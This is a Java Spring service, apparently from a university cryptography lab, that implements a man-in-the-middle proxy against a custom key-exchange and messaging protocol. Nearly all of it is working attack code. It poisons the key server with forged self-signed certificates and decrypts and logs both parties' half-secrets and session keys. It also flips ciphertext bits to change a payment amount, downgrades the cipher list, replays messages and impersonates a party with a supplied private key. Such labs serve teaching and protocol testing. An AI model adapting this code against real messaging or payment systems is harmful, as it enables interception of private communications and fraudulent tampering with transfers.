package org.example.service;

import lombok.Getter;
import lombok.RequiredArgsConstructor;
import lombok.extern.slf4j.Slf4j;
import org.bouncycastle.asn1.x500.X500Name;
import org.bouncycastle.cert.X509v3CertificateBuilder;
import org.bouncycastle.cert.jcajce.JcaX509CertificateConverter;
import org.bouncycastle.cert.jcajce.JcaX509v3CertificateBuilder;
import org.bouncycastle.operator.ContentSigner;
import org.bouncycastle.operator.jcajce.JcaContentSignerBuilder;
import org.example.CipherEngine;
import org.example.ReadConfig;
import org.example.dto.MessageIn;
import org.example.model.Algorithm;
import org.example.model.Partner;
import org.example.model.ProxyModell;
import org.example.model.Victims;
import org.springframework.beans.factory.annotation.Value;
import org.springframework.http.MediaType;
import org.springframework.scheduling.annotation.Async;
import org.springframework.stereotype.Service;
import org.springframework.web.client.RestClient;
import tools.jackson.core.type.TypeReference;
import tools.jackson.databind.ObjectMapper;

import javax.crypto.Cipher;
import javax.crypto.spec.OAEPParameterSpec;
import javax.crypto.spec.PSource;
import java.io.ByteArrayOutputStream;
import java.math.BigInteger;
import java.nio.charset.StandardCharsets;
import java.security.*;
import java.security.cert.X509Certificate;
import java.security.interfaces.RSAPrivateKey;
import java.security.interfaces.RSAPublicKey;
import java.security.spec.MGF1ParameterSpec;
import java.security.spec.PKCS8EncodedKeySpec;
import java.security.spec.PSSParameterSpec;
import java.security.spec.RSAKeyGenParameterSpec;
import java.time.LocalDateTime;
import java.util.*;
import java.util.concurrent.ConcurrentHashMap;

@Service
@Slf4j
@RequiredArgsConstructor
public class ProxyService {
    private final StringBuffer logok = new StringBuffer();
    private final ObjectMapper objectMapper = new ObjectMapper();
    private final RestClient restClient;
    private final Victims victims = new Victims();
    private final Map<String, Victims> sessions = new ConcurrentHashMap<>();
    @Value("${public.url}")
    private String publicUrl;
    @Getter
    private volatile KeyPair rsaKeyPair;
    private volatile PrivateKey impersonatedPrivateKey;
    private volatile String impersonatedCert;
    private volatile String impersonatedId;


    public void attack(ProxyModell modell) throws Exception {


        if (modell.getMode().equals("passive")) {
            victims.setMsgSent(0);
            victims.setMode(modell.getMode());
            victims.setBitflip(false);
            victims.setName1(modell.getVictims().getFirst());
            victims.setName2(modell.getVictims().getLast());

            Partner partner1 = restClient.get().uri(modell.getKeyServer() + "/lookup/{id}", victims.getName1()).retrieve().body(Partner.class);

            victims.setUrl1(partner1.getUrl());
            victims.setCert1(partner1.getCert());

            Partner partner2 = restClient.get().uri(modell.getKeyServer() + "/lookup/{id}", victims.getName2()).retrieve().body(Partner.class);

            victims.setUrl2(partner2.getUrl());
            victims.setCert2(partner2.getCert());


            modifyAfterConfigure(modell.getKeyServer(), victims.getName1(), victims.getName2());
        }

        if (modell.getMode().equals("bitflip") || modell.getMode().equals("downgrade") || modell.getMode().equals("replay")) {
            victims.setOriginal_amount(modell.getOriginal_amount());
            victims.setTarget_amount(modell.getTarget_amount());
            victims.setMsgSent(0);
            victims.setMode(modell.getMode());
            victims.setBitflip(true);
            victims.setName1(modell.getVictims().getFirst());
            victims.setName2(modell.getVictims().getLast());

            Partner partner1 = restClient.get().uri(modell.getKeyServer() + "/lookup/{id}", victims.getName1()).retrieve().body(Partner.class);

            victims.setUrl1(partner1.getUrl());
            victims.setCert1(partner1.getCert());

            Partner partner2 = restClient.get().uri(modell.getKeyServer() + "/lookup/{id}", victims.getName2()).retrieve().body(Partner.class);

            victims.setUrl2(partner2.getUrl());
            victims.setCert2(partner2.getCert());

            regist(victims.getName1(), modell.getKeyServer(), victims.getCert1());
            regist(victims.getName2(), modell.getKeyServer(), victims.getCert2());

        }

        if ("impersonate".equals(modell.getMode())) {
            victims.setMode("impersonate");
            victims.setMsgSent(0);
            victims.setBitflip(false);
            victims.setName1(modell.getVictims().getFirst());
            victims.setName2(modell.getVictims().getLast());


            Partner partner1 = restClient.get().uri(modell.getKeyServer() + "/lookup/{id}", victims.getName1()).retrieve().body(Partner.class);
            victims.setUrl1(partner1.getUrl());
            victims.setCert1(partner1.getCert());

            Partner partner2 = restClient.get().uri(modell.getKeyServer() + "/lookup/{id}", victims.getName2()).retrieve().body(Partner.class);
            victims.setUrl2(partner2.getUrl());
            victims.setCert2(partner2.getCert());


            this.impersonatedId = modell.getImpersonate();
            this.impersonatedCert = modell.getCert();
            this.impersonatedPrivateKey = loadPrivateKeyFromPem(modell.getPrivate_key());


            regist(impersonatedId, modell.getKeyServer(), impersonatedCert);
            appendLog("-", "impersonate: " + impersonatedId + " megszemelyesitese aktiv");
        }

    }

    @Async
    public void processEnvelope(MessageIn messageIn) throws Exception {
        try {


            String sessionId = messageIn.getSession_id();
            Victims currentVictims = sessions.computeIfAbsent(sessionId, id -> createSessionVictims());
            appendLog(messageIn.getSession_id(), "fogadas, " + messageIn);
            if (messageIn.getType().equals("hello")) {
                if ("impersonate".equals(currentVictims.getMode())) {
                    byte[] helloBytes = Base64.getDecoder().decode(messageIn.getPayload());
                    Map<String, Object> helloMap = objectMapper.readValue(new String(helloBytes, StandardCharsets.UTF_8), new TypeReference<>() {
                    });
                    Map<String, Object> ackData = new LinkedHashMap<>();
                    Object rawAlgos = helloMap.get("algorithms");
                    if (rawAlgos instanceof List<?> algos && !algos.isEmpty()) {
                        Algorithm chosenAlgo = objectMapper.convertValue(algos.get(0), Algorithm.class);
                        currentVictims.setChosen(chosenAlgo);

                        byte[] nonceB = new byte[32];
                        new SecureRandom().nextBytes(nonceB);

                        ackData.put("algorithms", algos);
                        ackData.put("chosen", chosenAlgo);
                        ackData.put("nonce", Base64.getEncoder().encodeToString(nonceB));
                    }

                    byte[] ackBytes = objectMapper.writeValueAsBytes(ackData);
                    String ackBase64 = Base64.getEncoder().encodeToString(ackBytes);


                    byte[] th = Lab4Crypto.transcriptHash(sessionId, messageIn.getFrom(), impersonatedId, helloBytes, ackBytes);
                    currentVictims.setTranscriptHash(th);

                    MessageIn ackEnvelope = new MessageIn("ack", impersonatedId, messageIn.getFrom(), sessionId, ackBase64);
                    appendLog(sessionId, "impersonate: ack kuldese neki: " + messageIn.getFrom());
                    send(ackEnvelope, messageIn.getFrom());
                    return;
                }

                if ("downgrade".equals(currentVictims.getMode())) {
                    Map<String, Object> payload = decodeJson(messageIn.getPayload());
                    Object rawAlgos = payload.get("algorithms");
                    if (rawAlgos instanceof List<?> algos && algos.size() > 1) {
                        payload.put("algorithms", List.of(algos.get(algos.size() - 1)));
                        String newJson = objectMapper.writeValueAsString(payload);
                        messageIn.setPayload(Base64.getEncoder().encodeToString(newJson.getBytes(StandardCharsets.UTF_8)));
                        appendLog(sessionId, "downgrade: hello algoritmuslista lecsokkentve -> " + newJson);
                    }
                }

                currentVictims.setInitiator(messageIn.getFrom());
                send(messageIn, messageIn.getTo());
                appendLog(messageIn.getSession_id(), "tovabbitva neki: " + messageIn.getTo());
            } else if (messageIn.getType().equals("ack")) {
                Map<String, Object> payload = decodeJson(messageIn.getPayload());
                currentVictims.setChosen(objectMapper.convertValue(payload.get("chosen"), Algorithm.class));
                send(messageIn, messageIn.getTo());
                appendLog(messageIn.getSession_id(), "chosen algoritmus kinyerve, tovabbitva neki: " + messageIn.getTo());

                Algorithm aes128 = new Algorithm("AES-128", 16, "CBC", "SF");
                if (currentVictims.getBitflip() && !currentVictims.getChosen().equals(aes128)) {
                    appendLog(messageIn.getSession_id(), "hiba, a chosen algoritmus nem aes-128, cbc, sf " + messageIn.getTo());
                }
            } else if (messageIn.getType().equals("halfsecret")) {

                if ("impersonate".equals(currentVictims.getMode())) {
                    Map<String, Object> hsMap = decodeJson(messageIn.getPayload());
                    byte[] encA = Base64.getDecoder().decode((String) hsMap.get("enc"));
                    byte[] sigA = Base64.getDecoder().decode((String) hsMap.get("sig"));

                    String otherCertPem = messageIn.getFrom().equals(currentVictims.getName1()) ? currentVictims.getCert1() : currentVictims.getCert2();
                    PublicKey otherPubKey = extractPublicKeyFromCert(otherCertPem);

                    // sig_A ellenőrzés
                    ByteArrayOutputStream verifyIn = new ByteArrayOutputStream();
                    verifyIn.write(Lab4Crypto.lp("lab4-A"));
                    verifyIn.write(currentVictims.getTranscriptHash());
                    verifyIn.write(Lab4Crypto.lp(encA));

                    if (!Lab4Crypto.verifyPss(otherPubKey, verifyIn.toByteArray(), sigA)) {
                        appendLog(sessionId, "impersonate: HIBA ervenytelen sig_A");
                        return;
                    }
                    currentVictims.setEncABytes(encA);


                    byte[] halfsecretA = decryptRsaOaepBytes(impersonatedPrivateKey, encA);


                    byte[] halfsecretB = new byte[32];
                    new SecureRandom().nextBytes(halfsecretB);

                    // HKDF-SHA256
                    byte[] ikm = new byte[halfsecretA.length + halfsecretB.length];
                    System.arraycopy(halfsecretA, 0, ikm, 0, halfsecretA.length);
                    System.arraycopy(halfsecretB, 0, ikm, halfsecretA.length, halfsecretB.length);

                    byte[] salt = currentVictims.getTranscriptHash();
                    int keyLength = getKeyLengthBytes(currentVictims.getChosen().getCipher());

                    currentVictims.setKEncAB(Lab4Crypto.hkdfSha256(ikm, salt, "lab4 enc A->B", keyLength));
                    currentVictims.setKMacAB(Lab4Crypto.hkdfSha256(ikm, salt, "lab4 mac A->B", 32));
                    currentVictims.setKEncBA(Lab4Crypto.hkdfSha256(ikm, salt, "lab4 enc B->A", keyLength));
                    currentVictims.setKMacBA(Lab4Crypto.hkdfSha256(ikm, salt, "lab4 mac B->A", 32));


                    byte[] encB = encryptRsaOaepBytes(otherPubKey, halfsecretB);

                    ByteArrayOutputStream sigInputB = new ByteArrayOutputStream();
                    sigInputB.write(Lab4Crypto.lp("lab4-B"));
                    sigInputB.write(currentVictims.getTranscriptHash());
                    sigInputB.write(Lab4Crypto.lp(encA));
                    sigInputB.write(Lab4Crypto.lp(encB));
                    byte[] sigB = Lab4Crypto.signPss(impersonatedPrivateKey, sigInputB.toByteArray());

                    Map<String, String> hsPayloadB = Map.of("enc", Base64.getEncoder().encodeToString(encB), "sig", Base64.getEncoder().encodeToString(sigB));
                    String hsBase64B = Base64.getEncoder().encodeToString(objectMapper.writeValueAsBytes(hsPayloadB));

                    MessageIn hsEnvelope = new MessageIn("halfsecret", impersonatedId, messageIn.getFrom(), sessionId, hsBase64B);
                    appendLog(sessionId, "impersonate: halfsecret kuldese neki: " + messageIn.getFrom());
                    send(hsEnvelope, messageIn.getFrom());
                    return;
                }

                if ("bitflip".equals(currentVictims.getMode())
                        || "downgrade".equals(currentVictims.getMode())
                        || "replay".equals(currentVictims.getMode())) {
                    send(messageIn, messageIn.getTo());
                    appendLog(messageIn.getSession_id(), "tovabbitva neki: " + messageIn.getTo());
                    return;
                }
                 if (messageIn.getFrom().equals(currentVictims.getInitiator())) {
                    if (currentVictims.getInitiator().equals(currentVictims.getName1())) {
                        byte[] partnerSecret = decryptRsaOaep(rsaKeyPair.getPrivate(), messageIn.getPayload());
                        currentVictims.setHalfsecret1(partnerSecret);
                        appendLog(messageIn.getSession_id(), " Kezdemenyzeyo partner feltitok visszafejtve: " + HexFormat.of().formatHex(partnerSecret));
                        String encryptedSecret = encryptRsaOaep(extractPublicKeyFromCert(currentVictims.getCert2()), partnerSecret);
                        MessageIn hsEnvelope = new MessageIn("halfsecret", messageIn.getFrom(), messageIn.getTo(), messageIn.getSession_id(), encryptedSecret);
                        appendLog(messageIn.getSession_id(), "kuldes, " + hsEnvelope);
                        send(hsEnvelope, messageIn.getTo());
                    } else {
                        byte[] partnerSecret = decryptRsaOaep(rsaKeyPair.getPrivate(), messageIn.getPayload());
                        currentVictims.setHalfsecret2(partnerSecret);
                        appendLog(messageIn.getSession_id(), " Kezdemenyezo partner feltitok visszafejtve: " + HexFormat.of().formatHex(partnerSecret));
                        String encryptedSecret = encryptRsaOaep(extractPublicKeyFromCert(currentVictims.getCert1()), partnerSecret);
                        MessageIn hsEnvelope = new MessageIn("halfsecret", messageIn.getFrom(), messageIn.getTo(), messageIn.getSession_id(), encryptedSecret);
                        appendLog(messageIn.getSession_id(), "kuldes, " + hsEnvelope);
                        send(hsEnvelope, messageIn.getTo());
                    }
                } else {
                    if (messageIn.getFrom().equals(currentVictims.getName1())) {
                        byte[] partnerSecret = decryptRsaOaep(rsaKeyPair.getPrivate(), messageIn.getPayload());
                        currentVictims.setHalfsecret1(partnerSecret);
                        appendLog(messageIn.getSession_id(), " Valaszolo partner feltitok visszafejtve: " + HexFormat.of().formatHex(partnerSecret));
                        String encryptedSecret = encryptRsaOaep(extractPublicKeyFromCert(currentVictims.getCert2()), partnerSecret);
                        MessageIn hsEnvelope = new MessageIn("halfsecret", messageIn.getFrom(), messageIn.getTo(), messageIn.getSession_id(), encryptedSecret);
                        appendLog(messageIn.getSession_id(), "kuldes, " + hsEnvelope);
                        send(hsEnvelope, messageIn.getTo());
                    } else {
                        byte[] partnerSecret = decryptRsaOaep(rsaKeyPair.getPrivate(), messageIn.getPayload());
                        currentVictims.setHalfsecret2(partnerSecret);
                        appendLog(messageIn.getSession_id(), " Valaszolo partner feltitok visszafejtve: " + HexFormat.of().formatHex(partnerSecret));
                        String encryptedSecret = encryptRsaOaep(extractPublicKeyFromCert(currentVictims.getCert1()), partnerSecret);
                        MessageIn hsEnvelope = new MessageIn("halfsecret", messageIn.getFrom(), messageIn.getTo(), messageIn.getSession_id(), encryptedSecret);
                        appendLog(messageIn.getSession_id(), "kuldes, " + hsEnvelope);
                        send(hsEnvelope, messageIn.getTo());
                    }

                    deriveSharedKey(currentVictims, sessionId);
                }

            } else if (messageIn.getType().equals("msg")) {

                if ("impersonate".equals(currentVictims.getMode())) {
                    Algorithm algo = currentVictims.getChosen();
                    int ivLen = "ECB".equalsIgnoreCase(algo.getMode()) ? 0 : algo.getBlocksize();
                    byte[] combined = Base64.getDecoder().decode(messageIn.getPayload());

                    long receivedCtr = java.nio.ByteBuffer.wrap(combined, 0, 8).getLong();
                    byte[] iv = Arrays.copyOfRange(combined, 8, 8 + ivLen);
                    byte[] ciphertext = Arrays.copyOfRange(combined, 8 + ivLen, combined.length - 32);
                    byte[] receivedTag = Arrays.copyOfRange(combined, combined.length - 32, combined.length);

                    byte[] expectedTag = Lab4Crypto.msgTag(currentVictims.getKMacAB(), "msg", sessionId, receivedCtr, iv, ciphertext);
                    if (!MessageDigest.isEqual(expectedTag, receivedTag)) {
                        appendLog(sessionId, "impersonate: MAC hiba (msg)");
                        return;
                    }

                    ReadConfig.Config cfg = new ReadConfig.Config();
                    cfg.setCipher(algo.getCipher());
                    cfg.setBlocksize(algo.getBlocksize());
                    cfg.setMode(algo.getMode());
                    cfg.setPadding(algo.getPadding());
                    cfg.setKeyBase64(Base64.getEncoder().encodeToString(currentVictims.getKEncAB()));
                    cfg.setIvBase64(Base64.getEncoder().encodeToString(iv));

                    String plaintext = new String(new CipherEngine(cfg).decrypt(ciphertext), StandardCharsets.UTF_8);
                    checkAndLogTransfer(sessionId, plaintext);

                    long ctr = currentVictims.getSendCounter();
                    currentVictims.setSendCounter(ctr + 1);

                    byte[] replyIv = "ECB".equalsIgnoreCase(algo.getMode()) ? new byte[0] : randomBytes(algo.getBlocksize());
                    String replyText = "Valasz a proxytol (impersonate): " + impersonatedId;

                    ReadConfig.Config replyCfg = new ReadConfig.Config();
                    replyCfg.setCipher(algo.getCipher());
                    replyCfg.setBlocksize(algo.getBlocksize());
                    replyCfg.setMode(algo.getMode());
                    replyCfg.setPadding(algo.getPadding());
                    replyCfg.setKeyBase64(Base64.getEncoder().encodeToString(currentVictims.getKEncBA()));
                    replyCfg.setIvBase64(Base64.getEncoder().encodeToString(replyIv));

                    byte[] replyCiphertext = new CipherEngine(replyCfg).encrypt(replyText.getBytes(StandardCharsets.UTF_8));
                    byte[] replyTag = Lab4Crypto.msgTag(
                            currentVictims.getKMacBA(), "msg", sessionId, ctr, replyIv, replyCiphertext
                    );

                    java.nio.ByteBuffer out = java.nio.ByteBuffer.allocate(8 + replyIv.length + replyCiphertext.length + replyTag.length);
                    out.putLong(ctr);
                    out.put(replyIv);
                    out.put(replyCiphertext);
                    out.put(replyTag);

                    String replyBase64 = Base64.getEncoder().encodeToString(out.array());
                    MessageIn replyEnvelope = new MessageIn("msg", impersonatedId, messageIn.getFrom(), sessionId, replyBase64);
                    appendLog(sessionId, "impersonate: valasz msg kuldese (ctr=" + ctr + ") neki: " + messageIn.getFrom());
                    send(replyEnvelope, messageIn.getFrom());
                    return;

                }

                if ("replay".equals(currentVictims.getMode())) {
                    appendLog(messageIn.getSession_id(), "kuldes, " + messageIn);
                    send(messageIn, messageIn.getTo());
                    if (!currentVictims.isReplayed()) {
                        currentVictims.setReplayed(true);
                        appendLog(sessionId, "replay: elkapott msg ujrakuldese -> " + messageIn.getTo());
                        send(messageIn, messageIn.getTo());
                    }
                    return;
                }

                if ("bitflip".equals(currentVictims.getMode())) {
                    // csak az elsoben van utalas
                    if (currentVictims.getInitiator().equals(messageIn.getFrom()) && currentVictims.getMsgSent().equals(0)) {
                        byte[] payloadBytes = Base64.getDecoder().decode(messageIn.getPayload());
                        byte[] origBytes = currentVictims.getOriginal_amount().getBytes(StandardCharsets.UTF_8);
                        byte[] targetBytes = currentVictims.getTarget_amount().getBytes(StandardCharsets.UTF_8);

                        for (int i = 0; i < 9; i++) {
                            byte mask = (byte) (origBytes[i] ^ targetBytes[i]);
                            payloadBytes[i + 7] = (byte) (payloadBytes[i + 7] ^ mask);
                        }
                        appendLog(messageIn.getSession_id(), "modositottuk az utalast");
                        String modifiedPayload = Base64.getEncoder().encodeToString(payloadBytes);
                        messageIn.setPayload(modifiedPayload);
                        currentVictims.setMsgSent(1);
                    }

                    appendLog(messageIn.getSession_id(), "kuldes, " + messageIn);
                    send(messageIn, messageIn.getTo());
                } else {
                    String plaintext = decryptMsg(currentVictims, sessionId, messageIn.getPayload());
                    checkAndLogTransfer(sessionId, plaintext);
                    appendLog(messageIn.getSession_id(), "kuldes, " + messageIn);
                    send(messageIn, messageIn.getTo());
                }
            } else if (messageIn.getType().equals("bye")) {
                if ("impersonate".equals(currentVictims.getMode())) {
                    Algorithm algo = currentVictims.getChosen();
                    int ivLen = "ECB".equalsIgnoreCase(algo.getMode()) ? 0 : algo.getBlocksize();
                    byte[] combined = Base64.getDecoder().decode(messageIn.getPayload());

                    long receivedCtr = java.nio.ByteBuffer.wrap(combined, 0, 8).getLong();
                    byte[] iv = Arrays.copyOfRange(combined, 8, 8 + ivLen);
                    byte[] ciphertext = Arrays.copyOfRange(combined, 8 + ivLen, combined.length - 32);
                    byte[] receivedTag = Arrays.copyOfRange(combined, combined.length - 32, combined.length);

                    byte[] expectedTag = Lab4Crypto.msgTag(
                            currentVictims.getKMacAB(), "bye", sessionId, receivedCtr, iv, ciphertext
                    );
                    if (!MessageDigest.isEqual(expectedTag, receivedTag)) {
                        appendLog(sessionId, "impersonate: MAC hiba (bye)");
                        return;
                    }

                    sessions.remove(sessionId);
                    appendLog(sessionId, "impersonate: session lezarva (ervenyes bye fogadva)");
                    return;
                }
                sessions.remove(sessionId);
                appendLog(messageIn.getSession_id(), "kuldes, " + messageIn);
                send(messageIn, messageIn.getTo());
            }
        } catch (Exception e) {
            appendLog(messageIn.getSession_id(), "TAMADAS MEGSZAKADT (" + messageIn.getType() + "): " + e.getClass().getSimpleName() + " - " + e.getMessage());
        }
    }

    // BouncyCastle segítségével önaláírt X.509 tanúsítvány a proxy saját kulcsához
    private String generateSelfSignedCertPem(String clientId, KeyPair kp) throws Exception {
        X500Name subject = new X500Name("CN=" + clientId);
        BigInteger serial = new BigInteger(64, new SecureRandom()).abs().add(BigInteger.ONE);
        Date notBefore = new Date(System.currentTimeMillis() - 60_000L);
        Date notAfter = new Date(System.currentTimeMillis() + 86_400_000L);

        X509v3CertificateBuilder builder = new JcaX509v3CertificateBuilder(subject, serial, notBefore, notAfter, subject, kp.getPublic());
        ContentSigner signer = new JcaContentSignerBuilder("SHA256withRSA").build(kp.getPrivate());
        X509Certificate cert = new JcaX509CertificateConverter().getCertificate(builder.build(signer));

        return "-----BEGIN CERTIFICATE-----\n" + Base64.getMimeEncoder(64, "\n".getBytes(StandardCharsets.US_ASCII)).encodeToString(cert.getEncoded()) + "\n-----END CERTIFICATE-----\n";
    }


    public void deriveSharedKey(Victims currentVictims, String sessionId) throws Exception {
        byte[] keyB, keyA;
        if (currentVictims.getInitiator().equals(currentVictims.getName1())) {
            keyA = currentVictims.getHalfsecret1();
            keyB = currentVictims.getHalfsecret2();
        } else {
            keyA = currentVictims.getHalfsecret2();
            keyB = currentVictims.getHalfsecret1();
        }
        int keyLength = getKeyLengthBytes(currentVictims.getChosen().getCipher());

        MessageDigest sha256 = MessageDigest.getInstance("SHA-256");
        sha256.update(keyA);
        sha256.update(keyB);
        byte[] fullHash = sha256.digest();
        byte[] derivedKey = Arrays.copyOf(fullHash, keyLength);
        currentVictims.setSharedKeyBytes(derivedKey);

        appendLog(sessionId, "kozos szimmetrikus kulcs: " + HexFormat.of().formatHex(derivedKey));
    }

    private void send(MessageIn messageIn, String clienId) {
        String url;
        if (clienId.equals(victims.getName1())) {
            url = victims.getUrl1();
        } else {
            url = victims.getUrl2();
        }
        restClient.post().uri(url + "/inbox").contentType(MediaType.APPLICATION_JSON).body(messageIn).retrieve().toBodilessEntity();
    }

    private void appendLog(String sessionId, String event) {
        String line = LocalDateTime.now() + ", proxy " + ", session_id: " + sessionId + ",event: " + event;
        log.info(line);
        logok.append(line).append("\n");
    }

    public synchronized void modifyAfterConfigure(String currentKeyServerUrl, String clientId, String clientId2) throws Exception {

        KeyPairGenerator kpg = KeyPairGenerator.getInstance("RSA");
        kpg.initialize(new RSAKeyGenParameterSpec(2048, RSAKeyGenParameterSpec.F4));
        this.rsaKeyPair = kpg.generateKeyPair();

        RSAPublicKey publicKey = (RSAPublicKey) this.rsaKeyPair.getPublic();
        RSAPrivateKey privateKey = (RSAPrivateKey) this.rsaKeyPair.getPrivate();

        byte[] nBytes = toUnsignedBytes(publicKey.getModulus());
        byte[] eBytes = toUnsignedBytes(publicKey.getPublicExponent());
        byte[] dBytes = toUnsignedBytes(privateKey.getPrivateExponent());

        appendLog("-", "RSA-2048 kulcspar generalva -> n=" + HexFormat.of().formatHex(nBytes) + ", e=" + HexFormat.of().formatHex(eBytes) + ", d=" + HexFormat.of().formatHex(dBytes));

        String fakeCert1 = generateSelfSignedCertPem(clientId, this.rsaKeyPair);
        String fakeCert2 = generateSelfSignedCertPem(clientId2, this.rsaKeyPair);

        regist(clientId, currentKeyServerUrl, fakeCert1);
        regist(clientId2, currentKeyServerUrl, fakeCert2);

    }

    public void regist(String clientId, String currentKeyServerUrl, String certPem) {
        Partner regist = new Partner(clientId, publicUrl, certPem);

        appendLog("-", "regisztracio kuldese (POST " + currentKeyServerUrl + "/register), url: " + publicUrl);

        restClient.post().uri(currentKeyServerUrl + "/register").contentType(MediaType.APPLICATION_JSON).body(regist).retrieve().toBodilessEntity();

        appendLog("-", "regisztracio sikeres (" + currentKeyServerUrl + "/register)");
    }

    private byte[] toUnsignedBytes(BigInteger value) {
        byte[] bytes = value.toByteArray();
        if (bytes.length > 1 && bytes[0] == 0) {
            return Arrays.copyOfRange(bytes, 1, bytes.length);
        }
        return bytes;
    }

    private Map<String, Object> decodeJson(String base64Payload) throws Exception {
        byte[] decodedBytes = Base64.getDecoder().decode(base64Payload);
        String json = new String(decodedBytes, StandardCharsets.UTF_8);
        return objectMapper.readValue(json, new TypeReference<>() {
        });
    }

    public String encryptRsaOaep(PublicKey publicKey, byte[] data) throws Exception {
        Cipher cipher = Cipher.getInstance("RSA/ECB/OAEPPadding");
        OAEPParameterSpec oaepParams = new OAEPParameterSpec("SHA-256", "MGF1", MGF1ParameterSpec.SHA256, PSource.PSpecified.DEFAULT);
        cipher.init(Cipher.ENCRYPT_MODE, publicKey, oaepParams);
        byte[] encrypted = cipher.doFinal(data);
        return Base64.getEncoder().encodeToString(encrypted);
    }

    public byte[] decryptRsaOaep(PrivateKey privateKey, String base64Ciphertext) throws Exception {
        byte[] cipherBytes = Base64.getDecoder().decode(base64Ciphertext);
        Cipher cipher = Cipher.getInstance("RSA/ECB/OAEPPadding");
        OAEPParameterSpec oaepParams = new OAEPParameterSpec("SHA-256", "MGF1", MGF1ParameterSpec.SHA256, PSource.PSpecified.DEFAULT);
        cipher.init(Cipher.DECRYPT_MODE, privateKey, oaepParams);
        return cipher.doFinal(cipherBytes);
    }

    private PublicKey extractPublicKeyFromCert(String certPem) throws Exception {
        java.security.cert.CertificateFactory cf = java.security.cert.CertificateFactory.getInstance("X.509");
        X509Certificate cert = (X509Certificate) cf.generateCertificate(new java.io.ByteArrayInputStream(certPem.getBytes(StandardCharsets.UTF_8)));
        return cert.getPublicKey();
    }


    public String getLog() {
        return logok.toString();
    }

    private Victims createSessionVictims() {
        Victims sessionVictims = new Victims();
        sessionVictims.setName1(victims.getName1());
        sessionVictims.setName2(victims.getName2());
        sessionVictims.setUrl1(victims.getUrl1());
        sessionVictims.setUrl2(victims.getUrl2());
        sessionVictims.setCert1(victims.getCert1());
        sessionVictims.setCert2(victims.getCert2());
        sessionVictims.setBitflip(victims.getBitflip());
        sessionVictims.setMode(victims.getMode());
        sessionVictims.setReplayed(false);
        sessionVictims.setMsgSent(0);
        sessionVictims.setOriginal_amount(victims.getOriginal_amount());
        sessionVictims.setTarget_amount(victims.getTarget_amount());
        return sessionVictims;
    }

    private int getKeyLengthBytes(String cipher) {
        return switch (cipher.toUpperCase()) {
            case "AES-128" -> 16;
            case "AES-192" -> 24;
            case "AES-256" -> 32;
            case "DES" -> 8;
            case "3DES" -> 24;
            case "VIGENERE-BIN", "CUSTOM" -> 16;
            default -> throw new IllegalArgumentException("Ismeretlen titkosító algoritmus: " + cipher);
        };
    }

    private String decryptMsg(Victims currentVictims, String sessionId, String base64Payload) throws Exception {
        Algorithm algo = currentVictims.getChosen();
        byte[] combined = Base64.getDecoder().decode(base64Payload);

        int ivLen = "ECB".equalsIgnoreCase(algo.getMode()) ? 0 : algo.getBlocksize();
        byte[] iv = Arrays.copyOfRange(combined, 0, ivLen);
        byte[] ciphertext = Arrays.copyOfRange(combined, ivLen, combined.length);

        ReadConfig.Config config = new ReadConfig.Config();
        config.setCipher(algo.getCipher());
        config.setBlocksize(algo.getBlocksize());
        config.setMode(algo.getMode());
        config.setPadding(algo.getPadding());
        config.setKeyBase64(Base64.getEncoder().encodeToString(currentVictims.getSharedKeyBytes()));
        config.setIvBase64(Base64.getEncoder().encodeToString(iv));

        CipherEngine engine = new CipherEngine(config);
        byte[] plaintextBytes = engine.decrypt(ciphertext);
        String plaintext = new String(plaintextBytes, StandardCharsets.UTF_8);

        appendLog(sessionId, "visszafejtes elotti szoveg (base64): " + base64Payload + " | visszafejtes utani szoveg: [" + plaintext + "]");
        return plaintext;
    }

    public void checkAndLogTransfer(String sessionId, String plaintext) {
        if (plaintext != null && plaintext.startsWith("OSSZEG=")) {
            String osszeg = null;
            String token = null;
            String megjegyzes = null;
            for (String part : plaintext.split(";")) {
                if (part.startsWith("OSSZEG=")) {
                    osszeg = part.substring("OSSZEG=".length()).trim();
                } else if (part.startsWith("TOKEN=")) {
                    token = part.substring("TOKEN=".length()).trim();
                } else if (part.startsWith("MEGJEGYZES=")) {
                    megjegyzes = part.substring("MEGJEGYZES=".length()).trim();
                }
            }
            if (osszeg != null && token != null) {
                appendLog(sessionId, "UTALAS osszeg=" + osszeg + " token=" + token + " megjegyzes=" + megjegyzes);
                return;
            }
        }
        appendLog(sessionId, "dekodolt uzenet: " + plaintext);
    }

    private PrivateKey loadPrivateKeyFromPem(String pem) throws Exception {
        try (org.bouncycastle.openssl.PEMParser parser =
                     new org.bouncycastle.openssl.PEMParser(new java.io.StringReader(pem))) {
            Object obj = parser.readObject();
            org.bouncycastle.openssl.jcajce.JcaPEMKeyConverter converter =
                    new org.bouncycastle.openssl.jcajce.JcaPEMKeyConverter();
            if (obj instanceof org.bouncycastle.openssl.PEMKeyPair kp) {
                return converter.getKeyPair(kp).getPrivate();
            } else if (obj instanceof org.bouncycastle.asn1.pkcs.PrivateKeyInfo pki) {
                return converter.getPrivateKey(pki);
            }
            throw new IllegalArgumentException("Ismeretlen PEM privát kulcs formátum: " + obj);
        }
    }


    private String signRsaPss(PrivateKey privateKey, byte[] data) throws Exception {
        Signature sig = Signature.getInstance("RSASSA-PSS");
        sig.setParameter(new PSSParameterSpec("SHA-256", "MGF1", MGF1ParameterSpec.SHA256, 32, 1));
        sig.initSign(privateKey);
        sig.update(data);
        return Base64.getEncoder().encodeToString(sig.sign());
    }

    private byte[] encryptRsaOaepBytes(PublicKey publicKey, byte[] data) throws Exception {
        Cipher cipher = Cipher.getInstance("RSA/ECB/OAEPPadding");
        OAEPParameterSpec oaepParams = new OAEPParameterSpec(
                "SHA-256",
                "MGF1",
                MGF1ParameterSpec.SHA256,
                PSource.PSpecified.DEFAULT
        );
        cipher.init(Cipher.ENCRYPT_MODE, publicKey, oaepParams);
        return cipher.doFinal(data);
    }

    private byte[] decryptRsaOaepBytes(PrivateKey privateKey, byte[] cipherBytes) throws Exception {
        Cipher cipher = Cipher.getInstance("RSA/ECB/OAEPPadding");
        OAEPParameterSpec oaepParams = new OAEPParameterSpec(
                "SHA-256",
                "MGF1",
                MGF1ParameterSpec.SHA256,
                PSource.PSpecified.DEFAULT
        );
        cipher.init(Cipher.DECRYPT_MODE, privateKey, oaepParams);
        return cipher.doFinal(cipherBytes);
    }

    private byte[] randomBytes(int length) {
        byte[] bytes = new byte[length];
        new SecureRandom().nextBytes(bytes);
        return bytes;
    }
}

